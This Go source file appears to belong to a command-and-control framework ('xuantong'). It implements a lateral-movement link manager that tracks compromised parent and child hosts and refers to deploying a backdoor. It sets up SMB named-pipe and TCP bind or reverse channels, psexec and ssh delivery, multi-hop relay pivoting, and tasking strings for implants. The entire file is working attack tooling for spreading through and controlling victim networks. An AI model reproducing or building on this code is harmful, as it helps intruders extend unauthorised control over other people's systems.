package lateral

import (
	"crypto/hmac"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"

	"gorm.io/gorm"

	"xuantong/internal/httpworker/localcfg"
	"xuantong/pkg/model"
	sdklateral "xuantong/sdk/lateral"
)

// 链路状态词表由 SDK 提供（全仓唯一一份），此处只做本地别名。
const (
	statePending  = sdklateral.StatePending
	stateActive   = sdklateral.StateActive
	stateOffline  = sdklateral.StateOffline
	stateClosed   = sdklateral.StateClosed
	stateExpired  = sdklateral.StateExpired
	stateOrphaned = sdklateral.StateOrphaned

	defaultTTL     = 600
	defaultRetry   = 5
	maxConnTimeout = 3600
)

var pipeNamePattern = regexp.MustCompile(`^[A-Za-z0-9._-]{1,64}$`)

// Options 是横向链路管理器的装配参数。
type Options struct {
	DB         *gorm.DB
	Secret     []byte // 节点本地秘密（内置实现复用 keys.payload_secret）
	PublicAddr string // 中继 WS 的对外地址
	TLS        bool
	Route      string // 随机中继路径
	Control    http.Handler
	TLSConfig  *tls.Config
	MaxLinks   int
	MaxDepth   int
	MaxStreams int
	PendingTTL time.Duration
	OfflineTTL time.Duration

	// Relay 是叶子数据面中转策略（lateral.relay）：默认关闭，白名单为空
	// 表示拒绝全部。白名单的解析/校验在配置层（localcfg）完成。
	Relay localcfg.Relay
	// Logf 记录系统日志；数据面中转的拒绝/超限、子链路经中继建立失败等
	// 审计点都写这里。为 nil 时静默（测试装配）。
	Logf func(path, msg string)
}

// Manager 维护链路台账、中继会话与虚拟监听器。
type Manager struct {
	opts Options

	// relayRules 是解析后的 lateral.relay.allow 白名单；配置非法时为空
	// （fail-closed：拒绝全部中转目标，而不是放行）。
	relayRules []localcfg.RelayAllowRule

	mu       sync.Mutex
	sessions map[string]*session
}

// NewManager 创建管理器并恢复台账状态。
func NewManager(opts Options) *Manager {
	if opts.MaxLinks <= 0 {
		opts.MaxLinks = 64
	}
	if opts.MaxDepth <= 0 {
		opts.MaxDepth = 4
	}
	if opts.MaxStreams <= 0 {
		opts.MaxStreams = 32
	}
	if opts.Relay.MaxStreams <= 0 {
		opts.Relay.MaxStreams = 16
	}
	if opts.Relay.MaxBytesPerStream <= 0 {
		opts.Relay.MaxBytesPerStream = 1 << 30
	}
	if opts.PendingTTL <= 0 {
		opts.PendingTTL = time.Hour
	}
	if opts.OfflineTTL <= 0 {
		opts.OfflineTTL = 24 * time.Hour
	}
	m := &Manager{opts: opts, sessions: make(map[string]*session)}
	if opts.Relay.Enabled {
		rules, err := opts.Relay.AllowRules()
		if err != nil {
			// 配置层已校验；这里仍按失败关闭处理：宁可拒绝全部，也不放行
			// 一条解析不出来的规则。
			m.logf(relayLogPath, "lateral.relay.allow 解析失败，按拒绝全部处理："+err.Error())
		}
		m.relayRules = rules
	}
	m.recover()
	return m
}

// RelayEnabled 报告本节点是否启用了叶子数据面中转（OPEN(connect)）。
//
// 中继端点/处理器的装配不依赖该开关：OPEN(relay) 多级中继只在台账允许的
// 上下级链路之间放行，默认就可用；本开关只控制「代拨任意白名单目标」的
// 数据面中转能力，并作为 lateral_relay_v1 特征的声明依据。
func (m *Manager) RelayEnabled() bool { return m.opts.Relay.Enabled }

// logf 写系统日志；装配层没注入时静默。
func (m *Manager) logf(path, msg string) {
	if m.opts.Logf != nil {
		m.opts.Logf(path, msg)
	}
}

func (m *Manager) recover() {
	if m.opts.DB == nil {
		return
	}
	var links []model.LateralLink
	if err := m.opts.DB.Find(&links).Error; err != nil {
		return
	}
	now := time.Now().Unix()
	for _, l := range links {
		switch l.State {
		case stateActive:
			_ = m.opts.DB.Model(&model.LateralLink{}).Where("link_id=?", l.LinkId).
				Updates(map[string]any{"state": stateOffline, "updated_at": now}).Error
		case statePending:
			if l.CreatedAt > 0 && now-l.CreatedAt > int64(m.opts.PendingTTL/time.Second) {
				_ = m.opts.DB.Model(&model.LateralLink{}).Where("link_id=?", l.LinkId).
					Updates(map[string]any{"state": stateExpired, "updated_at": now}).Error
			}
		}
	}
}

// Create 创建一条 pending 链路。
//
// 第一里程碑不编译叶子载荷：返回的 object_key 为空，操作员用自己投递的
// 横向载荷建链。载荷编译在后续里程碑接入 Builder。
func (m *Manager) Create(req *CreateRequest) (*model.LateralLink, error) {
	if req == nil {
		return nil, fmt.Errorf("请求为空")
	}
	linkID, err := validateLinkID(req.LinkID)
	if err != nil {
		return nil, err
	}
	if m.opts.DB == nil {
		return nil, fmt.Errorf("数据库未初始化")
	}
	var existing model.LateralLink
	if err := m.opts.DB.Where("link_id=?", linkID).First(&existing).Error; err == nil {
		return nil, fmt.Errorf("链路 %s 已存在", linkID)
	} else if err != gorm.ErrRecordNotFound {
		return nil, err
	}
	var parent model.HostInfo
	if err := m.opts.DB.Where("id=?", req.ParentHostID).First(&parent).Error; err != nil {
		return nil, fmt.Errorf("父级主机不存在")
	}
	if !strings.Contains(parent.Caps, "lateral_parent_v1") {
		return nil, fmt.Errorf("父级未上报 lateral_parent_v1，需重新编译部署后门")
	}
	transport, direction := strings.ToLower(strings.TrimSpace(req.Transport)), strings.ToLower(strings.TrimSpace(req.Direction))
	if transport != "smb" && transport != "tcp" {
		return nil, fmt.Errorf("不支持的传输：%s", transport)
	}
	if direction != "bind" && direction != "reverse" {
		return nil, fmt.Errorf("不支持的方向：%s", direction)
	}
	if transport == "smb" {
		if !strings.EqualFold(parent.OsType, "windows") || !strings.EqualFold(req.OS, "windows") {
			return nil, fmt.Errorf("SMB 仅支持 Windows 父级与 Windows 目标")
		}
	}
	// 投递技术的父级平台矩阵：psexec 只能由 Windows 父级执行、ssh 只能由
	// Linux 父级执行（目标平台矩阵在 rpcserver 侧校验，这里复核父级一侧）。
	technique := strings.ToLower(strings.TrimSpace(req.Technique))
	if technique == "" {
		technique = "manual"
	}
	switch technique {
	case "manual":
	case "psexec":
		if !strings.EqualFold(parent.OsType, "windows") || transport != "smb" {
			return nil, fmt.Errorf("psexec 仅支持 Windows 父级与 smb 传输")
		}
	case "ssh":
		if !strings.EqualFold(parent.OsType, "linux") || transport != "tcp" {
			return nil, fmt.Errorf("ssh 仅支持 Linux 父级与 tcp 传输")
		}
	default:
		return nil, fmt.Errorf("不支持的投递技术：%s", technique)
	}
	depth, root, err := m.depthOf(parent)
	if err != nil {
		return nil, err
	}
	if depth > m.opts.MaxDepth {
		return nil, fmt.Errorf("链路深度超过上限 %d", m.opts.MaxDepth)
	}
	parentAddr, leafAddr, err := addresses(transport, direction, req.TargetHost, req.PipeName, req.Port)
	if err != nil {
		return nil, err
	}
	var n int64
	_ = m.opts.DB.Model(&model.LateralLink{}).Where("state IN ?", []string{statePending, stateActive, stateOffline}).Count(&n).Error
	if n >= int64(m.opts.MaxLinks) {
		return nil, fmt.Errorf("链路数已达上限 %d", m.opts.MaxLinks)
	}
	now := time.Now().Unix()
	row := &model.LateralLink{
		LinkId: linkID, ParentHostId: parent.Id, Transport: transport, Direction: direction,
		ParentAddr: parentAddr, LeafAddr: leafAddr, Technique: firstNonEmpty(req.Technique, "manual"),
		State: statePending, Depth: depth, Remark: req.Remark, Operator: req.Operator,
		CreatedAt: now, UpdatedAt: now,
	}
	if err := m.opts.DB.Create(row).Error; err != nil {
		return nil, err
	}
	_ = root
	return row, nil
}

// depthOf 返回新链路的深度（父级深度 + 1）与根 host id。
func (m *Manager) depthOf(parent model.HostInfo) (int, string, error) {
	if strings.TrimSpace(parent.LateralJSON) != "" {
		var info HostLateral
		if err := json.Unmarshal([]byte(parent.LateralJSON), &info); err == nil && info.LinkID != "" {
			if info.Depth+1 > m.opts.MaxDepth {
				return 0, "", fmt.Errorf("链路深度超过上限 %d", m.opts.MaxDepth)
			}
			return info.Depth + 1, info.RootHostID, nil
		}
	}
	return 1, parent.Id, nil
}

// List 列举链路。
func (m *Manager) List(parentHostID, state string) ([]model.LateralLink, error) {
	if m.opts.DB == nil {
		return nil, nil
	}
	q := m.opts.DB.Order("created_at desc")
	if parentHostID != "" {
		q = q.Where("parent_host_id=?", parentHostID)
	}
	if state != "" {
		q = q.Where("state=?", state)
	}
	var rows []model.LateralLink
	err := q.Find(&rows).Error
	return rows, err
}

// Get 按 link_id 取链路。
func (m *Manager) Get(linkID string) (*model.LateralLink, error) {
	if m.opts.DB == nil {
		return nil, fmt.Errorf("数据库未初始化")
	}
	var row model.LateralLink
	if err := m.opts.DB.Where("link_id=?", linkID).First(&row).Error; err != nil {
		return nil, err
	}
	return &row, nil
}

// Delete 无条件删除链路记录，仅供 CreateLateralLink 的**创建失败回滚**使用：
// 此刻链路刚落库、无中继会话也无子级，直接删行不会留下孤儿。
// 面向操作员的删除仍走 Revoke（只允许 closed/expired）。
func (m *Manager) Delete(linkID string) error {
	return m.opts.DB.Where("link_id=?", linkID).Delete(&model.LateralLink{}).Error
}

// Revoke 撤销链路；purge=true 且已 closed/expired 时删除记录。
func (m *Manager) Revoke(linkID string, purge bool) error {
	row, err := m.Get(linkID)
	if err != nil {
		return err
	}
	if purge {
		switch row.State {
		case stateClosed, stateExpired:
			m.closeSession(linkID, 3, "revoked")
			return m.opts.DB.Where("link_id=?", linkID).Delete(&model.LateralLink{}).Error
		default:
			return fmt.Errorf("只能删除已关闭或已过期的链路（当前 %s）", row.State)
		}
	}
	m.closeSession(linkID, 3, "revoked")
	now := time.Now().Unix()
	return m.opts.DB.Model(&model.LateralLink{}).Where("link_id=?", linkID).
		Updates(map[string]any{"state": stateClosed, "updated_at": now}).Error
}

// GetTask 返回 0xB6 内容；只对 pending/offline 且中继未连接返回。
//
// 父级主机自身是内网叶子（多级中继）时返回 stream 形式：父级拨不到监听器，
// 只能用自己的上行链路 OPEN(relay) 把子链路字节交上来，因此既不需要也不
// 允许在内容里出现中继地址与 relay_key。
func (m *Manager) GetTask(linkID string) (string, error) {
	row, err := m.Get(linkID)
	if err != nil {
		return "", err
	}
	switch row.State {
	case statePending, stateOffline:
	default:
		return "", fmt.Errorf("链路当前状态 %s，不能启动", row.State)
	}
	if m.hasSession(linkID) {
		return "", fmt.Errorf("链路中继已建立，不能重复下发")
	}
	if m.parentIsLateralLeaf(row.ParentHostId) {
		// xtl1|stream|-|<child_link_id>|<transport>|<direction>|<parent_addr>|<timeout>|<retry>
		return fmt.Sprintf("xtl1|stream|-|%s|%s|%s|%s|%d|%d",
			row.LinkId, row.Transport, row.Direction, row.ParentAddr, defaultTTL, defaultRetry), nil
	}
	key, err := m.relayKey(linkID)
	if err != nil {
		return "", err
	}
	scheme := "ws"
	if m.opts.TLS {
		scheme = "wss"
	}
	if strings.TrimSpace(m.opts.PublicAddr) == "" {
		return "", fmt.Errorf("节点未配置 public_addr")
	}
	url := scheme + "://" + m.opts.PublicAddr + m.opts.Route + "?link=" + linkID
	return fmt.Sprintf("xtl1|ws|%s|%s|%s|%s|%s|%s|%d|%d",
		url, key, row.LinkId, row.Transport, row.Direction, row.ParentAddr, defaultTTL, defaultRetry), nil
}

// parentIsLateralLeaf 判断链路父级主机本身是否是内网叶子（多级中继场景）。
//
// 父级台账的 lateral_json.parent_host_id 非空即说明它自己也是经链路接入的
// 内网主机；这种情况下它无法直连监听器节点，0xB6 必须下发 stream 形式。
func (m *Manager) parentIsLateralLeaf(hostID string) bool {
	if m.opts.DB == nil || strings.TrimSpace(hostID) == "" {
		return false
	}
	var host model.HostInfo
	if err := m.opts.DB.Select("lateral_json").Where("id=?", hostID).First(&host).Error; err != nil {
		return false
	}
	info, err := sdklateral.ParseHostLateral(host.LateralJSON)
	return err == nil && info != nil && strings.TrimSpace(info.ParentHostID) != ""
}

// LeafKey 返回叶子载荷需要内嵌的 link_key（hex）。
//
// 只供同进程的载荷编译使用；MUST NOT 出现在任何 RPC 应答或日志里。
func (m *Manager) LeafKey(linkID string) (string, error) { return m.linkKey(linkID) }

// HostLateral 是写入 c2_hostinfo.lateral_json 的结构。
//
// 形状由 SDK 提供（横向链路的规范元数据格式），内置实现只做别名，
// 保证第三方实现者与内置实现产出同一份 JSON。
type HostLateral = sdklateral.HostLateral

// ApplyHost 在叶子 alive 时写入链路元数据并绑定 child_host_id。
func (m *Manager) ApplyHost(info *model.HostInfo, linkID string) error {
	row, err := m.Get(linkID)
	if err != nil {
		return fmt.Errorf("链路不存在")
	}
	switch row.State {
	case stateClosed, stateExpired:
		return fmt.Errorf("链路已关闭或过期")
	}
	root := row.ParentHostId
	var parent model.HostInfo
	if err := m.opts.DB.Where("id=?", row.ParentHostId).First(&parent).Error; err == nil {
		if strings.TrimSpace(parent.LateralJSON) != "" {
			var pi HostLateral
			if json.Unmarshal([]byte(parent.LateralJSON), &pi) == nil && pi.RootHostID != "" {
				root = pi.RootHostID
			}
		}
		if parent.RemoteIp != "" {
			info.RemoteIp = parent.RemoteIp
		}
	}
	hl := HostLateral{
		LinkID: row.LinkId, ParentHostID: row.ParentHostId, RootHostID: root,
		Depth: row.Depth, Transport: row.Transport, Direction: row.Direction,
		ParentAddr: row.ParentAddr, State: stateActive,
	}
	b, _ := json.Marshal(hl)
	info.LateralJSON = string(b)
	now := time.Now().Unix()
	if row.ChildHostId == "" {
		if err := m.opts.DB.Model(&model.LateralLink{}).Where("link_id=?", row.LinkId).
			Updates(map[string]any{"child_host_id": info.Id, "state": stateActive, "updated_at": now}).Error; err != nil {
			return err
		}
	} else if row.ChildHostId != info.Id {
		return fmt.Errorf("链路已绑定另一台主机")
	}
	return nil
}

// RevokeByHost 在移除主机时级联处理链路：
//   - 作为父级的链路：关闭中继，置 orphaned（后代 host 保留，供操作员清理）；
//   - 作为子级的链路：关闭中继，置 closed。
func (m *Manager) RevokeByHost(hostID string) {
	if m.opts.DB == nil || strings.TrimSpace(hostID) == "" {
		return
	}
	var rows []model.LateralLink
	if err := m.opts.DB.Where("parent_host_id = ? OR child_host_id = ?", hostID, hostID).Find(&rows).Error; err != nil {
		return
	}
	now := time.Now().Unix()
	for _, row := range rows {
		m.closeSession(row.LinkId, 3, "host removed")
		state := stateClosed
		if row.ParentHostId == hostID {
			state = stateOrphaned
			m.orphanChildHost(row.ChildHostId)
		}
		_ = m.opts.DB.Model(&model.LateralLink{}).Where("link_id=?", row.LinkId).
			Updates(map[string]any{"state": state, "updated_at": now}).Error
	}
}

// orphanChildHost 把父级被移除后留下的叶子 host 标记为 orphaned，
// 保留台账供操作员清理，同时让前端不再把它当成正常 online 子主机。
func (m *Manager) orphanChildHost(hostID string) {
	if m.opts.DB == nil || strings.TrimSpace(hostID) == "" {
		return
	}
	var h model.HostInfo
	if err := m.opts.DB.Where("id=?", hostID).First(&h).Error; err != nil {
		return
	}
	meta := HostLateral{}
	if strings.TrimSpace(h.LateralJSON) != "" {
		_ = json.Unmarshal([]byte(h.LateralJSON), &meta)
	}
	meta.State = stateOrphaned
	raw, err := json.Marshal(meta)
	if err != nil {
		return
	}
	_ = m.opts.DB.Model(&model.HostInfo{}).Where("id=?", hostID).
		Updates(map[string]any{"lateral_json": string(raw)}).Error
}

// HostLateralJSON 返回指定 link 的 host 元数据 JSON（用于直连主机清空）。
func (m *Manager) HostLateralJSON(linkID string) string {
	row, err := m.Get(linkID)
	if err != nil {
		return ""
	}
	b, _ := json.Marshal(HostLateral{
		LinkID: row.LinkId, ParentHostID: row.ParentHostId, RootHostID: row.ParentHostId,
		Depth: row.Depth, Transport: row.Transport, Direction: row.Direction,
		ParentAddr: row.ParentAddr, State: row.State,
	})
	return string(b)
}

// linkKey/relayKey 从节点秘密派生；不落盘。
func (m *Manager) linkKey(linkID string) (string, error) {
	return m.derive("xt-lateral/v1/link-key", linkID)
}

func (m *Manager) relayKey(linkID string) (string, error) {
	return m.derive("xt-lateral/v1/relay-key", linkID)
}

func (m *Manager) derive(domain, linkID string) (string, error) {
	id, err := hex.DecodeString(strings.TrimSpace(linkID))
	if err != nil || len(id) != 16 {
		return "", fmt.Errorf("link_id 非法")
	}
	if len(m.opts.Secret) != 32 {
		return "", fmt.Errorf("节点秘密未初始化")
	}
	h := hmac.New(sha256.New, m.opts.Secret)
	_, _ = h.Write([]byte(domain))
	_, _ = h.Write(id)
	return hex.EncodeToString(h.Sum(nil)), nil
}

// Route 返回中继端点的随机路径。
func (m *Manager) Route() string { return m.opts.Route }

// CreateRequest 是管理器创建链路的入参。
type CreateRequest struct {
	ParentHostID string
	LinkID       string
	Transport    string
	Direction    string
	TargetHost   string
	PipeName     string
	Port         int32
	LeafAddr     string
	OS           string
	Arch         string
	Technique    string
	Operator     string
	Remark       string
}

func validateLinkID(s string) (string, error) {
	s = strings.ToLower(strings.TrimSpace(s))
	b, err := hex.DecodeString(s)
	if err != nil || len(b) != 16 {
		return "", fmt.Errorf("link_id 必须是 32 位十六进制")
	}
	return s, nil
}

func addresses(transport, direction, target, pipe string, port int32) (parent, leaf string, err error) {
	target = strings.TrimSpace(target)
	if target == "" || strings.ContainsAny(target, "| \t\r\n") {
		return "", "", fmt.Errorf("目标主机非法")
	}
	if transport == "smb" {
		if !pipeNamePattern.MatchString(pipe) {
			return "", "", fmt.Errorf("管道名非法")
		}
		if direction == "bind" {
			return `\\` + target + `\pipe\` + pipe, `\\.\pipe\` + pipe, nil
		}
		return `\\.\pipe\` + pipe, `\\` + target + `\pipe\` + pipe, nil
	}
	if port < 1 || port > 65535 {
		return "", "", fmt.Errorf("端口越界")
	}
	p := strconv.Itoa(int(port))
	if direction == "bind" {
		return target + ":" + p, ":" + p, nil
	}
	return ":" + p, target + ":" + p, nil
}

func firstNonEmpty(v, fallback string) string {
	if strings.TrimSpace(v) == "" {
		return fallback
	}
	return v
}
